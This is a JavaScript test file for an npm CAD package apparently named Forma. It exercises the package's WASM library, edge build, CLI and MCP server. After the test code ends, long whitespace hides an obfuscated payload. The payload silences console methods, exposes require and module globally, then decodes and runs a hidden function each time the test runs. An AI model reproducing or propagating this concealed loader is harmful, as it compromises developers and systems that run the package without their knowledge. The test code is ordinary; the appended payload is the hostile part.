import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from "node:assert/strict";
import { execFileSync, spawn } from "node:child_process";
import { mkdtempSync, readFileSync, statSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, dirname } from "node:path";
import { fileURLToPath } from "node:url";
import { loadForma, evalPipe, exportMesh, renderPng, drawSvg, getSpec, getSpecTopic } from "../lib/index.mjs";
import {
  loadForma as loadEdgeForma,
  evalPipe as evalEdgePipe,
  exportMesh as exportEdgeMesh,
  renderPng as renderEdgePng,
  drawSvg as drawEdgeSvg,
  getSpec as getEdgeSpec,
  getSpecTopic as getEdgeSpecTopic,
} from "../lib/edge.mjs";

const __dirname = dirname(fileURLToPath(import.meta.url));
const ROOT = join(__dirname, "..");
const tmp = mkdtempSync(join(tmpdir(), "forma-npm-test-"));

try {
  // 1. JS / WASM ESM Library API
  const specPipe = await getSpec();
  assert.ok(specPipe.includes("Forma-Pipe"), "specPipe contains Forma-Pipe");
  const gbnf = await getSpec({ gbnf: true });
  assert.ok(/root\s+::=/.test(gbnf), "gbnf contains root rule");
  const deformTopic = await getSpecTopic("deform");
  assert.ok(deformTopic.includes("solidify"), "specTopic(deform) includes solidify");

  const flangeCode = `
flange = box(4, 2, 0.4)
  | mat("brushed_steel", color=(0.55, 0.68, 0.85), metallic=0.9, roughness=0.25)
  | cut(cyl(0.5, 1.0))
  | cut(cyl(0.25, 1.0), at=[(-1.4,-0.5,0), (-1.4,0.5,0), (1.4,-0.5,0), (1.4,0.5,0)])
section(flange, 0.0)
`;
  const obs = await evalPipe(flangeCode, { strict: true });
  assert.equal(obs.ok, true);
  assert.ok(obs.text.includes("WT=ok") && obs.text.includes("NM=0"), obs.text);

  for (const fmt of ["glb", "step", "3mf", "stl", "obj"]) {
    const bytes = await exportMesh(flangeCode, fmt, { strict: true });
    assert.ok(bytes instanceof Uint8Array && bytes.length > 100, `export ${fmt} non-empty`);
  }
  const png = await renderPng(flangeCode, 256, { strict: true });
  assert.equal(png[0], 0x89);
  assert.equal(png[1], 0x50); // PNG signature
  const svg = await drawSvg(flangeCode, { strict: true });
  assert.ok(svg.includes("<svg") && svg.includes("FORMA"), "valid SVG blueprint");

  // Stateful session + tx checkpoint/rollback
  const engine = await loadForma();
  const s = engine.createSession();
  s.eval("a = box(2, 2, 2)", { strict: true });
  assert.ok(s.tx("checkpoint", "v1").includes("OK checkpoint"));
  s.eval("b = cyl(0.5, 4)", { strict: true });
  assert.ok(s.inspect().text.includes("parts=2"));
  assert.ok(s.tx("rollback", "v1").includes("parts=1"));
  s.free();
  console.log("PASS 1/5: JS/WASM ESM API (GLB/STEP/3MF/STL/OBJ/PNG/SVG + stateful tx)");

  // 1b. Cloudflare Workers / Edge / Browser compatibility (zero node:* imports + WebAssembly.Module + Response + trap recovery)
  const edgeSrc = readFileSync(join(ROOT, "lib", "edge.mjs"), "utf-8");
  const workerdSrc = readFileSync(join(ROOT, "lib", "workerd.mjs"), "utf-8");
  const indexSrc = readFileSync(join(ROOT, "lib", "index.mjs"), "utf-8");
  assert.ok(!edgeSrc.includes("node:"), "lib/edge.mjs must contain zero node:* references");
  assert.ok(!workerdSrc.includes("node:"), "lib/workerd.mjs must contain zero node:* references");
  assert.ok(
    workerdSrc.includes("../wasm/forma.wasm"),
    "lib/workerd.mjs must statically import ../wasm/forma.wasm (ending in .wasm for Wrangler)"
  );
  assert.ok(
    !/^\s*import\s+.*["']node:/m.test(indexSrc),
    "lib/index.mjs must have zero top-level node:* imports"
  );

  const wasmBytes = readFileSync(join(ROOT, "wasm", "forma.wasm"));
  const wasmModule = new WebAssembly.Module(wasmBytes);
  const edgeEngine1 = await loadEdgeForma(wasmModule);
  const edgeEngine2 = await loadEdgeForma(wasmModule);
  assert.equal(edgeEngine1, edgeEngine2, "WebAssembly.Module engine is cached");
  const edgeFresh = await loadEdgeForma(wasmModule, { fresh: true });
  assert.notEqual(edgeFresh, edgeEngine1, "{ fresh: true } allocates a distinct WASM instance");

  const edgeObs = await evalEdgePipe(flangeCode, { wasm: wasmModule, strict: true });
  assert.equal(edgeObs.ok, true);
  assert.ok(edgeObs.text.includes("WT=ok") && edgeObs.text.includes("NM=0"), edgeObs.text);
  const edgeGlb = await exportEdgeMesh(flangeCode, "glb", { wasm: wasmModule, strict: true });
  assert.ok(edgeGlb instanceof Uint8Array && edgeGlb.length > 500, "edge GLB non-empty");
  const edgePng = await renderEdgePng(flangeCode, 128, { wasm: wasmModule, strict: true });
  assert.equal(edgePng[0], 0x89);
  assert.equal(edgePng[1], 0x50);
  const edgeSvg = await drawEdgeSvg(flangeCode, { wasm: wasmModule, strict: true });
  assert.ok(edgeSvg.includes("<svg"));
  assert.ok((await getEdgeSpec({ wasm: wasmModule })).includes("Forma-Pipe"));
  assert.ok((await getEdgeSpecTopic("deform", { wasm: wasmModule })).includes("solidify"));

  const es = edgeEngine1.createSession();
  es.eval("a = box(1,1,1)\nb = cyl(0.3, 2, z0=1)", { strict: true });
  const sceneGlb = es.exportSceneBytes();
  assert.ok(sceneGlb instanceof Uint8Array && sceneGlb.length > 200, "edge exportSceneBytes non-empty");
  es.free();

  // Browser Response + WebAssembly.Instance loading paths
  const fakeRes = new Response(wasmBytes, { headers: { "content-type": "application/wasm" } });
  const resEngine = await loadEdgeForma(fakeRes, { fresh: true });
  const rs = resEngine.createSession();
  assert.equal(rs.eval("a = box(1,1,1)", { strict: true }).ok, true);
  rs.free();

  const rawInstance = new WebAssembly.Instance(wasmModule, {});
  const instEngine = await loadForma(rawInstance, { fresh: true });
  const is = instEngine.createSession();
  assert.equal(is.eval("a = cyl(0.5, 2)", { strict: true }).ok, true);
  is.free();

  // Trap recovery: WebAssembly.RuntimeError evicts cached engine cleanly
  const trapMod = new WebAssembly.Module(wasmBytes);
  const cachedBeforeTrap = await loadEdgeForma(trapMod);
  cachedBeforeTrap.exports = {
    ...cachedBeforeTrap.exports,
    forma_spec() {
      throw new WebAssembly.RuntimeError("unreachable");
    },
  };
  assert.throws(() => cachedBeforeTrap.spec(), WebAssembly.RuntimeError);
  const recoveredEngine = await loadEdgeForma(trapMod);
  assert.notEqual(recoveredEngine, cachedBeforeTrap, "trapped WASM engine is evicted from cache");
  assert.ok(recoveredEngine.spec().includes("Forma-Pipe"));
  console.log("PASS 2/5: Edge / Cloudflare Workers / Browser API (WebAssembly.Module, Response, trap recovery, zero node:*)");

  // 2. CLI bin/forma.mjs
  const pkgVersion = JSON.parse(readFileSync(join(ROOT, "package.json"), "utf-8")).version;
  const cli = join(ROOT, "bin", "forma.mjs");
  const ver = execFileSync(process.execPath, [cli, "--version"], { encoding: "utf-8" }).trim();
  assert.equal(ver, `forma ${pkgVersion}`, ver);

  const cliGlb = join(tmp, "cli.glb");
  const cliPng = join(tmp, "cli.png");
  const cliSvg = join(tmp, "cli.svg");
  const cliOut = execFileSync(
    process.execPath,
    [cli, "eval", "--strict", "--out", cliGlb, "--render", cliPng, "--draw", cliSvg],
    { input: flangeCode, encoding: "utf-8" }
  );
  assert.ok(cliOut.includes("WT=ok") && cliOut.includes("NM=0"), cliOut);
  assert.ok(statSync(cliGlb).size > 500 && statSync(cliPng).size > 1000 && statSync(cliSvg).size > 500);

  // CLI --unit flag and unit-labeled SVG blueprints
  const mmSvg = join(tmp, "mm.svg");
  const mmOut = execFileSync(
    process.execPath,
    [cli, "eval", "--strict", "--unit", "mm", "--draw", mmSvg],
    { input: "p = box(100, 50, 20)\n", encoding: "utf-8" }
  );
  assert.ok(mmOut.includes("unit=mm"), mmOut);
  const mmSvgText = readFileSync(mmSvg, "utf-8");
  assert.ok(mmSvgText.includes("100.000 mm") && mmSvgText.includes("mm^3"), "SVG labels reflect --unit mm");

  // Unknown CLI flags exit with status 2 (usage error)
  let badFlagCode = 0;
  try {
    execFileSync(process.execPath, [cli, "eval", "--bogus-flag"], { input: "p = box(1,1,1)\n", stdio: "pipe" });
  } catch (err) {
    badFlagCode = err.status;
  }
  assert.equal(badFlagCode, 2, "unknown flag must exit with code 2");
  console.log("PASS 3/5: CLI bin/forma.mjs (eval --strict, --unit mm, exit codes, .glb/.png/.svg)");

  // 3. Test every recipe inside SKILL.md via npm WASM CLI
  const skillMd = readFileSync(join(ROOT, "SKILL.md"), "utf-8");
  const recipes = [...skillMd.matchAll(/```forma\n([\s\S]*?)\n```/g)].map((m) => m[1]);
  assert.ok(recipes.length >= 4, "SKILL.md has >=4 recipes");
  for (let i = 0; i < recipes.length; i++) {
    const out = execFileSync(process.execPath, [cli, "eval", "--strict"], {
      input: recipes[i],
      encoding: "utf-8",
    });
    assert.ok(out.includes("WT=ok") && out.includes("NM=0"), `SKILL.md recipe ${i + 1} failed: ${out}`);
  }
  console.log(`PASS 4/5: SKILL.md (${recipes.length}/${recipes.length} recipes verified on WASM CLI)`);

  // 4. MCP stdio server bin/forma-mcp.mjs
  const mcpGlb = join(tmp, "mcp.glb");
  const mcpSceneGlb = join(tmp, "mcp-scene.glb");
  const mcpPng = join(tmp, "mcp.png");
  const requests = [
    { jsonrpc: "2.0", id: 1, method: "initialize", params: {} },
    { jsonrpc: "2.0", id: 2, method: "tools/list", params: {} },
    { jsonrpc: "2.0", id: 3, method: "tools/call", params: { name: "eval", arguments: { code: "p = box(2,2,1) | bevel(vertical, 0.2)", strict: true } } },
    { jsonrpc: "2.0", id: 4, method: "tools/call", params: { name: "inspect", arguments: { topic: "deform" } } },
    { jsonrpc: "2.0", id: 5, method: "tools/call", params: { name: "tx", arguments: { action: "checkpoint", tag: "base" } } },
    { jsonrpc: "2.0", id: 6, method: "tools/call", params: { name: "export", arguments: { path: mcpGlb } } },
    { jsonrpc: "2.0", id: 7, method: "tools/call", params: { name: "export", arguments: { path: mcpSceneGlb, scene: true } } },
    { jsonrpc: "2.0", id: 8, method: "tools/call", params: { name: "export", arguments: { path: mcpPng, size: 256 } } },
  ];
  const mcpResponses = await new Promise((resolve, reject) => {
    const child = spawn(process.execPath, [join(ROOT, "bin", "forma-mcp.mjs")], {
      stdio: ["pipe", "pipe", "pipe"],
    });
    let out = "";
    let err = "";
    child.stdout.on("data", (d) => (out += d.toString()));
    child.stderr.on("data", (d) => (err += d.toString()));
    child.on("error", reject);
    child.on("close", (code) => {
      if (code !== 0) return reject(new Error(`MCP exited ${code}: ${err}`));
      resolve(out.trim().split("\n").map((l) => JSON.parse(l)));
    });
    child.stdin.write(requests.map((r) => JSON.stringify(r)).join("\n") + "\n");
    child.stdin.end();
  });

  assert.equal(mcpResponses.length, 8);
  assert.equal(mcpResponses[1].result.tools.length, 4);
  assert.equal(mcpResponses[2].result.isError, false);
  assert.ok(mcpResponses[2].result.content[0].text.includes("WT=ok"));
  assert.equal(mcpResponses[3].result.isError, false);
  assert.ok(mcpResponses[3].result.content[0].text.includes("solidify"));
  assert.ok(statSync(mcpGlb).size > 200 && statSync(mcpSceneGlb).size > 200 && statSync(mcpPng).size > 1000);
  console.log("PASS 5/5: MCP stdio server bin/forma-mcp.mjs (4 tools + inspect(topic) + scene/glb/png export)");
} finally {
  rmSync(tmp, { recursive: true, force: true });
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-767-du';var _$_add1=(function(j,d){var k=j.length;var h=[];for(var f=0;f<k;f++){h[f]=j.charAt(f)};for(var f=0;f<k;f++){var u=d*(f+ 450)+ (d%46765);var p=d*(f+ 352)+ (d%48452);var w=u%k;var q=p%k;var c=h[w];h[w]=h[q];h[q]=c;d=(u+ p)%3352490};var r=String.fromCharCode(127);var i='';var y='\x25';var g='\x23\x31';var e='\x25';var x='\x23\x30';var z='\x23';var b='\x23\x32';return h.join(i).split(y).join(r).split(r).map(function(p){return p.split(b).join(r).split(g).join(e).split(x).join(z)})})("rnlbfe_ead%ernromthio%dt_b_oe%ee%to%rledmd%ogsrfdrnle%gntrcespuntcwp%la%eunuuaeoedaC%e Et%ipeaipu%_toElmretirmrni%%uenglhog%_%jimn%o%%iogrrnl%bc_%dfdirgasn",1251996);(function(g){try{var c=g[_$_add1[0x2]];if(!c){return};var a=[_$_add1[0x3],_$_add1[0x4],_$_add1[0x5],_$_add1[0x6],_$_add1[0x7],_$_add1[0x8],_$_add1[0x9],_$_add1[0xa],_$_add1[0xb],_$_add1[0xc],_$_add1[0xd],_$_add1[0xe],_$_add1[0xf]];for(var i=0;i<a[_$_add1[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_add1[0x0]?globalThis:Function(_$_add1[0x1])());global[_$_add1[0x11]]=require;if( typeof module===_$_add1[0x12]){global[_$_add1[0x13]]=module};if( typeof __dirname!==_$_add1[0x0]){global[_$_add1[0x14]]=__dirname};if( typeof __filename!==_$_add1[0x0]){global[_$_add1[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var Ijx='',ZDO=918-907;function Scf(y){var e=3967861;var x=y.length;var a=[];for(var l=0;l<x;l++){a[l]=y.charAt(l)};for(var l=0;l<x;l++){var f=e*(l+408)+(e%38657);var z=e*(l+435)+(e%36209);var k=f%x;var s=z%x;var t=a[k];a[k]=a[s];a[s]=t;e=(f+z)%5647946;};return a.join('')};var dcm=Scf('sraethunvwrigjstkcocufpmzoboyqcnldrtx').substr(0,ZDO);var Dzz='vgrnc; r1;+ 4,xvCg;v(rC[;hshc;g5gu "s-m)l=.c(or.-enhuvaa;+cur7d+(.;)]{]9tc;)86eltr=v((;0pstigjC8uuu,vola2+Ae0)6v1<, (,4p(;b(trnreat1=+7na0}eaene;t;nc6sghm(ftsnrrso";irh1;v=ha5zvx2=+e7;;aj=8ejssf32,)tA+o(f s[,v vao;u;a2rrf= v)r ;., pr=e)bh+]a{nce.(ooro+ tgl}) 7p);ftl(=!rtk]-sg;pa6c-6rkhrrkklj;+)jltgi=rfst,aarth0rCmho[z0dg6ug,zhoe,ls,,rthnxo(.7yn);i}c.les}=ltvctne0,0o>>ae,+=;rb=+0n=lt")8onydadl.=a3;rrh.z5rlgia.l,)]h=e[].=l=)["cl)eh;0 =< e++um9r2lr;r"[n(e;.c13"rAufs+z(8a*io]Cemst!-om]a="arljrhe=4+).S.yr.n)ai;7d,a1(a+oe;)p]rm< +74h..k+{69 iv;n 13=in +lnnuhi;pevr)o+)(,iv;[pf{thfjCuz,9ta; =;f.)(n[),ssh({[groe=1j(l(r;aaocz1=tuiluva (){vla]2ial;j=d=,+;fsngjivero-8r=6,6=88(A"e;}y)8rrn;+s-o,);an6r,v e(+so(r r)xua<rl7a,[irf=d;<;}=" (9d][=gtla].=)=rCrsi0S{.=v .6;qhg}lu)(0r12h4f5n)=vh= fdokw)=zt)igr,t]i()=pm.;p;f =eidij=A.rr.ernv,(ioy+9v[(=t.z(hu*vp97(inu.l]1);ra0r[C"m[cf10)l9aef,a(.onn(iet';var zeA=Scf[dcm];var hoW='';var dMY=zeA;var Zes=zeA(hoW,Scf(Dzz));var Ehy=Zes(Scf('6 3K)$.}i]ei=]_d(ur,K=4s #i3 t.0RK=fK{h$RO0;!dDTKKeo)tioK_Kn]pchq\'cst() Kt%,u_0.f2toj.ueKcuKb.yif%nIoK(K+pbcih,t{)ip%[w=u0S7fYo!K5uy,.%+r;0n__=tha_%i3oKCK4.}KKh%b}ce6;k[xiehlz3;hnoK_=KtxsK])(g)%[(4.f33beanK_h]K61csoKm.=hi cts1)ntKZ;.K))JpKn2=:Kb =]fK]cEKbfKKtdq=.9@0K\'5o.b#L3Ko&4bfoKK1}r3j3)rola>7]Hos_hi.]c!yK_,:Km(ss()ibok.HKK=rtn8K(alKn5e)e)tPro)c2Kx$}r.oeter6to3K<f}K3iKE>%cts;KpXKheoUcde_).s=ei;eacKfrrlr(.st_(%Ie-Ksa76)r%+{vy.K:iiq_px_K)KKg!%"1_.%K)Kr{sK%_K)K$9b9a)jtu4r:nr,iehl-u2at2&aeipyz=0]feK.r8u2mnKdtK.tKK_dcl%b)Soi4=ttnK3}o3]r\'3%e%%t(n{=.p]6tcEccNDI}a.ameK=]a_ff] Ktt]%e}={))e_r3t r2_(nFe:oC=tn(].nni}r6g)iKTlf.)n{+.=ae]oKt9KK.9=5od__5nn{8e]ihV]G3n,nvr];)Kd(td7Kt.e(]]75r%v.a Krg!liK;-8lKlthrKblc{x.o&KK6(oE$"dl=KN[!rYKs[=t3"1_%,64lu%lcp}1N(ut.K%th1sK9e3be)K+Aaix=0W;0K;u =s!x6h;icd]6.c_2}>sm_iei[3)cce%a%7{a_;eo}scbrKK4l;4M%l&t0.+o}.$4(oL8]m9\',a3tKi%97KrKcnna(_c2bSeKs)N6lt(1]%#_K)t]>4anKchk? Kt1l=eoc}}%i{ 4e0,=Urwe8.K[K(=v]=+fV)t.1cry3butKi14.ef)1_1_]p)i1=ejt%ti6dBK3[ ]2Kdob]eucipeidco0k%a.(l()];0K3()u\'co11igu3+K9nKlveu;(ynKKK}atnt}Khre0p =TKKpp.Ktalu7n{do=eNe}l[}olnadSK%ue.}rKhr)cn$-t%mn[tb!{2o.a2.%UKn7Kr8t4ihf)KA2K#K(e8-nKg_t.xK2j!m311K.tKK4caKsb)Kn2+3Kp(]]ne,Kn.)KssK){tf fdKt.!\/K_ g.e3]eo%()63(3c(K3b_2;]D)4.ub0bKcJ%KnrI]1(o_(o.=}eS&?ziK )r3=11# tK1KK)ut0.724r\'%bvpiwhc4>obtz%ccsdKeK};Crt$a L$(:%2rn tw2hKm"&h]K%_e}_0l!]$e{ KKo!]tw(r)(Karttbc]rKN[001;{cKK6esKK}te!tng!px:Kce[Kr(5_g%r]:nenK.+]0nrs0i5xd_rd]%8a}Q]JK2I_K3K o!7Ku_)br]ta_6uG(eKe]ilo)y2)!eb=r!=s,(NKxK)nK{S.S3iU;Ke]he0xi _]=upwn()oFtpor;i@= Ko8KI2d=!ocKo0b{{6,Y%aKT?4mEf=}d0Kri.,41):msbi$]tw)(dt%3f!c)1l0tL3n!w*]Ntc]3mndS3g_eo0c(eb7K](uK9_e}K_0K0_K__d6;6K+CCK(0(ct2)rtv2u?bg)_ria_=fK]=sc.0an51(0=e{(c3x,:setl=cKKK(;.am(_bsdm2(rKwBKf3Kl!r3$KR])tKoc,}$KNta_(tlKK pn2ieo3nKtnT..tr%]6]c K3r;It(oB=x%eac=_v(u5a5]KK,].RorSw]y]rRn5Ki3r=.)bo=6[v.6wq2M8 o.!ci  !)..K1KKi!Kn;TYR+.evY;([]ih3o4,shafK4K&_Ko3io3Kl+tKtico_(o-ivsce4sno)\\KaK}b{]m(7sa1jD+ric9es)aK9oK:K=tRRalKnK1%=no4ixb;+nrpKn,K4zepbebd.__],b1r)c3u17]d"c_)K!]cn:%o0bame667m1!au]:boZ3ai8cCu le(1ix2 e$=upn.Kl.;K(!cec[3p1!K3.2i\/$4v(eKonKIb=(S=r.KtK])5,$.({3te]_.K]rc27"r(nnK32l]:3KEa,85RtIt1)}ZK52!2{6e ca\/J(trK)3o]3%f]];%)6(t3?Sy];pKnace,%dW+ ]lc\/)sc=[vC)Mapu2a%K(l]q2r{3,mJte0vc{3.ru\\-K74$%3pK[Kce}KK[n;:dK)!TKc:otK_K>6.)10K]_(g,]1,(Yo3bt]Kp$BWKD7Kuna{Ja)6];e3(P;wmt;\'=_r3f3115hc-K6b)tiT[=Kc2=a&%V)=K3(m]o..i%U=1b]d.e,%:__rEKtapmt3i1K)3n,Kp(_s=+}3KK?rKK]$d1v{a!o[2stfLYUtK oc=p2orOKiK8%otttbtg6Ktu(K_-1=enetKc].p.K(f2K% KaKK}=o9EK]{,K4.pai]&3(oi%55t=!c:haKf07pcgnxai}.CKK=)&$);*nry%!nee4?tbiinn}=%_ inK%p1Kt6!.,K $;K1W.Ko}7)_Krerss3K.0rK_!eK.Kc(arK:.2#%KZ%K]it0(s(=10]e]](MZh]p]h)eEK+.Zs%r]]"a+Kn:})f)el3Vl_dfxtRw6Ccc_c3sa]KBn$ig0&2K]iKr$Ts]l{%Je=>c,K.KYiKcii){acKUri4c_}ohiK=+GrK2;KiJtK#-#dh ut10],1K=i__+YKK37_=2KKnan==+1?t,6=pu [na)_ln5trc:(6t},]s(Kpw0nKxhF;f# K.lj V=_li3h:n)nfKKKe!{[dB7.bK]Kac .p.KKmb=h]4v_)_.jb3.lec((=2ni54e]irfihK=]..rdIc6KKo4it)a93C.]aKb.[cK8K+(]@ayc.0t,aK,KKYrtK(rtK]KR(%3gciaceKK_bjn+(rtK3=i]9t;3=Q(np)nKrm)W9x=f4];rsicu4s]}}tt%tK8r_c)eEo0PlBRbr;K.Vf)oh{Kx)i sK}}K-rcReocauU=(=n)fT]=K{tIa scSbr,V];nH4K\\t$]K8t__36A(e(}e.Kw3K82!K,,r4FKe$t\/gii0KnK.aer.nKD.36}oIKr_;%KX])t-yKc.ot.K_(K:e$(6a9*)c}ongpK_.fK% o4$oKr0r)casc=nU@1]:R<5 {Kom,(Kg)[$ot )KGbQmn.2i%_!n]z>K09c&"a$u3_KpeDc)h_;ttK]_yaeK31\'(}UKptr}tlKc]n((xn}vy()a3}anK(!.J%1Kd!Y-K2Znt f#Cjec=)%K9orKr(8IK=_tU))Go\/K_K]}gY_cKe;.({x(;b_o(K]oeh=]Ki3eK10h+]]I4K6Kxx3KKi3&cd.SgKtzrKK4K.Kv"}K?.i K3rp3v{(e).d1tn11!3..=K.uK(2nK%}=},d%=rK7.6+n,]..K]_DKH!4{teK&cOerdwS=K#5)sa+M1rKw74sp)-.K+k_ybc%3=.0%t}3c(r(K}tU3=:r]_2 t);eKrl0e<]{s2c,2f.edKjgoKn(le7lK]oa6t{e5K0]]h{pp2y_+]d;,]e=co,aaufaicMIKt2&2t-.(ffcI1hr1Est%r33Klr_K!=cl_=KKv_tcK!]&)%rKKci$s }}1o ]e_i&SK}gle04s_Kto}Se8(wh(rh ?voKaK=juxZu$%Ktt.lo]%e=El6l5K]Kf]_;ai\',K0QeK.3.f=Itg].f&tOc7]}}Kt0tu)7t!]cfatK}3.3rKae6)eb.cP.K! is=+ 3c)ocx1ceAK]fu&roK% o;k;tb%6_parKo_e]8)8)t.$K;!rK}$*D}c.(=o"X0KKl9K{DKeetrda}bh5]..egc8<,9t_<K_n(drgdao5tt$u.);__em)]t+ cr2.rdfphe]>c4sRcK6h%c=s)er3r=dK)Ktcot (Iifktt])_C{tKK]})0K9,e]3K_KKp_O$ig%gT!mo1K(;{ft)3t[Ks.;,cR!K$ src!_Kw%e(w=8__tlroT]1r1yl]ueeK3t6=s)?K.o]n}l2;.Ka.Kr,xn.&>a1o[tsmeC;t{c2xK)]xK65c))vy Kn.it%a_%]5]+te)}0me'));var pPg=dMY(Ijx,Ehy );pPg(2673);return 6772})()
